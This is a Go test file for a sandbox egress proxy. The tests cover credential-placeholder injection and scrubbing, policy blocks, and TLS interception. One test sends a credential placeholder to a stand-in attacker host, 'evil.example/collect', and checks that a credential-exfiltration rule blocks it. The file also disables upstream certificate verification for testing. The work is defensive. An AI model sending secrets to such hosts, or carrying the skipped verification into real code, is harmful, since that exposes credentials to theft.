package network

import (
	"context"
	"crypto/tls"
	"crypto/x509"
	"io"
	"net"
	"net/http"
	"net/http/httptest"
	"net/url"
	"strings"
	"testing"
)

func TestProxyInjectsScrubsAndDialsIP(t *testing.T) {
	secret := "p@ss/word token"
	t.Setenv("TARGET_TOKEN", secret)
	creds, err := NewStaticPlaceholderProvider([]Credential{
		{Placeholder: "{{CRED_USER_A}}", Source: "env:TARGET_TOKEN", BindHosts: []string{"example.com"}, BindPathPrefixes: []string{"/api/"}, Channel: "target"},
	})
	if err != nil {
		t.Fatal(err)
	}
	var upstreamBody string
	upstream := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		b, _ := io.ReadAll(r.Body)
		upstreamBody = string(b)
		_, _ = w.Write([]byte("echo " + string(b)))
	}))
	defer upstream.Close()
	var dialed string
	target := &SafeDialer{
		TargetAllow: []string{"example.com:80"},
		Channel:     "target",
		Lookup: func(ctx context.Context, host string) ([]net.IP, error) {
			return []net.IP{net.ParseIP("203.0.113.10")}, nil
		},
		DialTCP: func(ctx context.Context, network, addr string) (net.Conn, error) {
			dialed = addr
			return net.Dial(network, upstream.Listener.Addr().String())
		},
	}
	var recorded Exchange
	proxy := httptest.NewServer(&Proxy{
		Target: target,
		Creds:  creds,
		Record: func(ctx context.Context, rec Exchange) { recorded = rec },
		PreFlight: func(ctx context.Context, channel string, req *http.Request) error {
			if req.URL.Path == "/api/admin/reset" {
				return &BlockError{RuleID: "prod-safe-block-delete", Reason: "destructive path"}
			}
			return nil
		},
	})
	defer proxy.Close()
	client := &http.Client{Transport: &http.Transport{Proxy: http.ProxyURL(mustURL(t, proxy.URL))}}
	resp, err := client.Post("http://example.com/api/v1", "text/plain", strings.NewReader("tok={{CRED_USER_A}}"))
	if err != nil {
		t.Fatal(err)
	}
	respBody, _ := io.ReadAll(resp.Body)
	resp.Body.Close()
	if dialed != "203.0.113.10:80" {
		t.Fatalf("dialed %q", dialed)
	}
	if !strings.Contains(upstreamBody, secret) {
		t.Fatal("upstream did not receive the injected secret")
	}
	if strings.Contains(string(respBody), secret) || strings.Contains(recorded.RespBody, secret) || strings.Contains(recorded.ReqBody, secret) {
		t.Fatal("secret leaked to the client or the recorder")
	}
	if !strings.Contains(string(respBody), "{{CRED_USER_A}}") {
		t.Fatalf("client body %q", respBody)
	}

	blocked, err := client.Post("http://example.com/api/admin/reset", "text/plain", strings.NewReader("x"))
	if err != nil {
		t.Fatal(err)
	}
	blocked.Body.Close()
	if blocked.StatusCode != http.StatusUnavailableForLegalReasons || blocked.Header.Get("X-PCE-Policy-Block") != "true" {
		t.Fatalf("policy status %d headers %v", blocked.StatusCode, blocked.Header)
	}

	exfil, err := client.Post("http://evil.example/collect", "text/plain", strings.NewReader("{{CRED_USER_A}}"))
	if err != nil {
		t.Fatal(err)
	}
	exfil.Body.Close()
	if exfil.StatusCode != http.StatusUnavailableForLegalReasons || exfil.Header.Get("X-PCE-Rule-ID") != "cred_exfil_block" {
		t.Fatalf("exfil status %d rule %s", exfil.StatusCode, exfil.Header.Get("X-PCE-Rule-ID"))
	}
}

func TestProxyConnectMITM(t *testing.T) {
	upstream := httptest.NewTLSServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		_, _ = w.Write([]byte("mitm-ok"))
	}))
	defer upstream.Close()
	ca, _, _, err := generateCA()
	if err != nil {
		t.Fatal(err)
	}
	pool := x509Pool(t, ca)
	var dialed string
	target := &SafeDialer{
		TargetAllow:             []string{"example.com:443"},
		Channel:                 "target",
		AllowLoopbackForTesting: true,
		Lookup: func(ctx context.Context, host string) ([]net.IP, error) {
			return []net.IP{net.ParseIP("127.0.0.1")}, nil
		},
		DialTCP: func(ctx context.Context, network, addr string) (net.Conn, error) {
			dialed = addr
			return net.Dial(network, upstream.Listener.Addr().String())
		},
	}
	proxy := httptest.NewServer(&Proxy{
		Target: target,
		CA:     ca,
		UpstreamTLS: func(serverName string) *tls.Config {
			return &tls.Config{InsecureSkipVerify: true, MinVersion: tls.VersionTLS12}
		},
	})
	defer proxy.Close()
	client := &http.Client{Transport: &http.Transport{
		Proxy:           http.ProxyURL(mustURL(t, proxy.URL)),
		TLSClientConfig: &tls.Config{RootCAs: pool, ServerName: "example.com", MinVersion: tls.VersionTLS12},
	}}
	resp, err := client.Get("https://example.com/mitm")
	if err != nil {
		t.Fatal(err)
	}
	body, _ := io.ReadAll(resp.Body)
	resp.Body.Close()
	if string(body) != "mitm-ok" {
		t.Fatalf("body %q", body)
	}
	if dialed != "127.0.0.1:443" {
		t.Fatalf("dialed %q", dialed)
	}
}

func TestNoopEnforcer(t *testing.T) {
	dev, err := (NoopEnforcer{}).Setup(context.Background(), SandboxNetConfig{SandboxID: "sb", ProxyPort: 9})
	if err != nil || dev.ProxyAddr != "http://172.16.0.1:9" {
		t.Fatalf("%+v %v", dev, err)
	}
	if err := (NoopEnforcer{}).Teardown(context.Background(), "sb"); err != nil {
		t.Fatal(err)
	}
}

func mustURL(t *testing.T, raw string) *url.URL {
	t.Helper()
	u, err := url.Parse(raw)
	if err != nil {
		t.Fatal(err)
	}
	return u
}

func x509Pool(t *testing.T, ca *CA) *x509.CertPool {
	t.Helper()
	pool := x509.NewCertPool()
	if !pool.AppendCertsFromPEM(ca.CertificatePEM()) {
		t.Fatal("ca pem")
	}
	return pool
}
